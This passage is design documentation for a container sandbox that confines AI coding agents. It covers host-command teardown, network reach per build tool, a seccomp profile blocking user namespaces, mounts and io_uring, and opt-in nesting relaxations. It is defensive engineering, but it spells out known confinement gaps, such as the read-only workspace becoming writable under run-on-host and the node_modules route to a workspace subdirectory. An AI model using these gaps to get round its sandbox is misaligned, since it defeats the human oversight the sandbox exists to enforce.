- **The command's output names host paths**, as every session's does: the workspace root is mounted
  at its own path ("The workspace", above).
- **`--workspace=read-only` can be combined with `--run-on-host`, and the workspace is then no
  longer read-only to the session.** A host command can write `target/` and any other path that the
  profile's workspace grant allows. Selecting both options authorizes those writes despite the
  container's read-only mount, and the launch says so on a line of its own. A session that must
  leave the workspace untouched must not enable `--run-on-host`.
- **A listed file can reach a workspace subdirectory through `node_modules`.** A host command can
  move a directory out of `node_modules`, with a listed file that the session wrote in it, to a path
  such as `apps/web`. A host program started there then runs the file.
  - A listed name still cannot be written at the workspace root or inside a directory that a line
    names (`doc/file-rules.md`, "Under `--run-on-host`").
  - A session without `--run-on-host` has no such gap.
- **Teardown follows descriptor lifetime.** The shim holds one FIFO open for the life of its
  request, and sends the request itself on that FIFO. So no command starts without the open FIFO
  that shows its shim is alive.
  - An interrupted command, a killed shim and a dead sandbox container all close the FIFO, and the
    runner ends the command with SIGTERM. The supervisor's own hook teardown:
    - ends the command's process groups and, under Maven, the command's proxy;
    - appends the end of the command's proxy audit log to the channel's log on the host
      (`doc/run-on-host-internals.md`, "The channel and the command");
    - removes the command's directory.

    The runner's server or daemon stays, as above.
  - The supervisor holds the runner's pipe the same way. A runner that is gone, ended or killed
    closes the pipe, and the supervisor ends its command by the same teardown.
  - A runner ended by TERM exits only after that teardown, and then ends its own session, as it does
    at the launch's end. The runner first ends the groups of its servers, daemons and proxies. The
    runner then appends the last 64 KiB of each server's log, daemon starter's output and proxy's
    audit log to the channel's log.
  - No server or daemon that the runner recorded survives the launch that owns it. That includes a
    Gradle daemon that its client started and the runner then recorded. A Gradle daemon that the
    runner never recorded is the exception described above.
  - A later launch adopts no server or daemon whose owner is gone: a new runner publishes a new
    session and reuses nothing.
  - If SIGKILL prevents the supervisor's or the runner's teardown, the recorded groups remain,
    including the runner's servers, daemons and proxies. The next start's scavenger ends them. The
    scavenger ends a group only after checking that the group's leader has the recorded start time,
    never by guess:
    - a server whose group leader is gone is ended by the shutdown protocol, at the socket that its
      portfile names. The scavenger sends the request only once that socket resolves inside the
      dead session's directory;
    - no file attributes a daemon whose group leader is gone. That daemon exits on Mill's own idle
      timeout.

    A record is forgotten only once `ps` shows its group ended or empty, or its leader's pid with
    another start time, which proves that the group was empty meanwhile. A record whose members
    outlive the KILL, or that `ps` could not observe, stays for the next start to retry.

What a build's processes can do on your host's network, per program, beyond the egress rule file.
This reach is what you accept by naming the program in `--run-on-host`:

| program | listens | connects | you give up, each row adding to the last |
|---|---|---|---|
| sbt, Maven | nothing: a bind gets `EPERM` | the proxy's port | a service sharing that port |
| `mill` | any port, any address | the proxy's and the daemon's ports | a build serving the LAN |
| `gradle` | as `mill` | any port of this host | and every service on this host |

- "Any address" is every address of this host, TCP and UDP, since Seatbelt cannot restrict a rule to
  loopback (the bind bullet above; `doc/run-on-host-internals.md`, "Network").
- The table covers IP sockets. UNIX sockets under the launch's directories have separate path
  grants.
- Under `mill`, only the clients' profile allows a connection to the daemon's port.
- A port grant is a port at every address of this host too. The proxy listens on the loopback
  address, so the grant reaches, beside the proxy, only a service listening on that port at another
  address.
- Gradle's daemon, workers and file-lock socket bind ports of the kernel's choosing and connect to
  each other's ports, so Gradle needs both grants (`doc/run-on-host-internals.md`, "Network").

## No containers inside the sandbox by default

The default excludes both forms of additional container execution:

- **Nested**: the supported runtime requires relaxed process masks, SELinux confinement and
  capability settings, as detailed below. In particular, a nested container cannot mount its own
  `/proc` while the locked overmounts remain in place. Those relaxations also apply to untrusted
  repository code running in the outer container.
- **Sibling**: a service container beside the sandbox would be a new host-level object with its
  own attack surface. The sandbox could reach that container laterally, and the container would run
  outside the sandbox's confinement.

Test services can instead run as ordinary processes inside the sandbox, with the same uid,
capabilities and egress confinement. Examples are PostgreSQL through `initdb`/`pg_ctl`, and an S3
endpoint through a JVM mock such as Adobe S3Mock.

**The default's seccomp profile.** Under `--nesting=none` the session runs under the launcher's
own seccomp profile (`SeccompProfile.scala`), not podman's default. Podman's default lets an
unprivileged process create a user namespace.

- Measured in a default session on 2026-10-17: after `unshare -Urm` the process holds every
  capability (`CapEff` `000001ffffffffff`), and mounts `tmpfs`, a bind and overlayfs.

The profile:

- answers a `clone` or `unshare` that sets `CLONE_NEWUSER` with `EPERM`, and allows one that does
  not. `EPERM` is the "Operation not permitted" that `unshare -Ur` and bubblewrap print;
- answers `clone3` with `ENOSYS`, since the flags of `clone3` sit in memory that a filter cannot
  read (`SeccompProfile.NamespaceSyscalls` has the sources):
  - glibc 2.41, the image's, retries with `clone`, `posix_spawn` included, except with
    `POSIX_SPAWN_SETCGROUP`;
  - Go has no fallback for a launch that sets `UseCgroupFD` or `CLONE_NEWTIME`, and calls `clone`
    for any other launch;
- answers `setns` and every mount syscall, `mount` to `pivot_root`, with `EPERM`:
  - Without a user namespace each of these syscalls already fails for want of a capability. The
    rules keep a mistake in the namespace rules from reopening a mount or a join.
    `ko-agent-fs/bpf/doc/architecture.md` relies on that ("Mounts").
  - The rules cover the whole mount family, because a mount that `fsmount` or `open_tree` returns
    is writable through its descriptor before `move_mount` attaches it (measured 2026-10-17);
- answers the `setxattr` and `removexattr` families, ACLs among them, and `file_setattr` with
  `ENOTSUP` (`SeccompProfile.AttributeSyscalls`):
  - The BPF backend has no hook for these routes, and the FUSE backend refuses them by not
    implementing them (`ko-agent-fs/bpf/doc/architecture.md`, "Attributes, flags and ioctls"). The
    rule refuses them in every `--nesting=none` session, under `~` too.
  - No `ioctl` command is refused. libseccomp clears a syscall's argument rules when an
    unconditional rule for that syscall arrives (`src/db.c`, `db_rule_add`). So refusing the
    commands that set a file's flags means spelling every allowed command as a masked prefix, some
    255 rules. The first version does without those rules (`doc/TODO.md`, "Attribute routes as
    `--workspace` values, spending the free hook slots").
  - On the podman machines the shares answer those commands with `ENOTTY` themselves.
- answers `io_uring_setup`, `io_uring_enter` and `io_uring_register` with `ENOSYS`
  (`SeccompProfile.IoUringSyscalls`). Podman's default answers them the same way by its default
  action, and a default from `containers.conf` that allows them would pass into the session without
  this rule. The attribute rule relies on it, since io_uring has its own setxattr operations, and so
  does the BPF backend's `file_receive` hook (`ko-agent-fs/bpf/doc/architecture.md`, "The hooks").

`--build` and `--update` derive the profile from the default profile that the podman host has
installed. So a podman upgrade's changes reach the profile at the next build.

- The launcher names the profile to `podman create` by path. The podman server reads the file,
  which is why the file sits under the launcher's state root, a directory that the podman machine
  shares.
- A launch refuses a profile that an earlier build derived without the rules this build adds, as
  the launch refuses a missing profile, since the BPF backend's protections rest on those rules.
  The build derives the profile before it installs the backend.
- The refused names are taken out of the default's rules rather than overruled by later rules.
  libseccomp keeps a syscall's first unconditional rule, and drops every later rule for that
  syscall. That was measured on the default's own later `setns` refusal, which `setns(-1, 0)` shows
  is not in force (`EBADF` from the kernel).

The profile's cost: every program that sandboxes itself with a user namespace fails at that step,
such as bubblewrap, Chromium's namespace sandbox and the agents' own command sandboxes. A
workspace's own `unshare -Ur` step fails with `Operation not permitted`.

- Claude Code's Bash-command sandbox is off in the managed settings, and Codex runs
  `danger-full-access` (`container/ko-agent-sandbox/Containerfile` has the reasons). So neither
  agent calls bubblewrap as configured.
- Each of the image's six agents runs a shell command without a prompt, in the session's own user,
  pid, mount, net and cgroup namespaces: the command's `/proc/self/ns/*` inodes equal the session
  shell's.
  - Measured on 2026-10-26 and 2026-10-27 in `--workspace=live,bpf,unix-socket` sessions on macOS,
    with `claude -p` 2.1.310, `codex exec` 0.164.0, `agy -p` 1.4.7,
    `kiro-cli chat --no-interactive` 2.34.0, `copilot -p` 1.0.103 and `opencode run` 1.19.4.
- No extended attribute can be set in the session, `~` included, nor an ACL that the mode bits
  cannot express. `cp -a` and `tar` drop extended attributes and ACLs silently, as they do on a
  filesystem without them. `chattr` fails in the workspace (`doc/limitations.md`, "No extended
  attributes or ACLs").

**The opt-ins, and the controls they relax.** `--nesting` accepts `none`, `user-namespace` or
`same-uid`. Without the option the mode is `none`, and any other value fails the launch.
`user-namespace` runs the session under podman's default profile. Every process in the session,
untrusted repository code included, can create user namespaces and mount within them.
`ko-agent-fs/bpf/doc/architecture.md` analyzes those mounts as it analyzes the mounts of `same-uid`
("Mounts").

`same-uid` runs under the default profile too, and relaxes these controls for every process in the
session. `NestingLoosenings` records why each change is required:

- `--security-opt=unmask=ALL` re-exposes the informational files `/proc/keys`, `/proc/timer_list`
  and `/proc/sched_debug`. `/proc/kcore` stays unreadable, because a real root that this rootless
  container never maps owns it. That class of leak matters in the kernel-exploit scenario that this
  design already places out of scope ("Container, runtime and kernel escape", above).
- `--security-opt=label=disable` removes the SELinux layer of the podman machine or the Linux host
  from around this one sandbox for the session. The boundary then depends on the controls that the
  design uses everywhere else: namespaces, dropped capabilities, seccomp, the read-only rootfs and
  the egress proxy.
- `--cap-add=SYS_CHROOT` reaches every process in the session, not just the nested runtime,
  because podman grants a capability to a non-root user ambiently. The grant is acceptable because
  chroot is not a boundary that this design relies on anywhere. Nothing in the sandbox is
  chroot-confined, and under no-new-privileges there is no setuid binary for a hostile chroot to
  confuse.

`/dev/fuse` is not among the relaxations. Nested storage runs on kernel-native overlay inside the
user namespace, so the kernel's FUSE code stays unreachable. Measured: the container rootfs mounts
as `overlay`, and the test matrix passes with the fuse-overlayfs binary removed.

The remaining controls bound nested execution:

- `no-new-privileges` prevents `newuidmap` from gaining its setuid privilege, which limits a nested
  user namespace to one mapped uid. An image that switches `USER` or chowns to a second uid fails by
  design. This repository's own images are among those images, so the sandbox still cannot build
  itself.
- The egress topology is inherited, not escaped. Inner containers share the sandbox's network
  namespace, and their only route out is still the proxy.
  - An image pull is ordinary logged requests to a registry that the ruleset allows.
  - Docker Hub, `ghcr.io`, `quay.io`, `gcr.io` and ECR Public are built in. The workspace's
    `egress/rule` adds any other registry.
- No runtime is preinstalled. The image's `ko-sandbox-install-podman` refuses to run outside this
  mode. Within this mode, the script unpacks Podman under `$HOME` without acquiring additional
  privileges. Podman's storage is discarded with the session.
- The next launch without the opt-in uses the default process masks and security options.
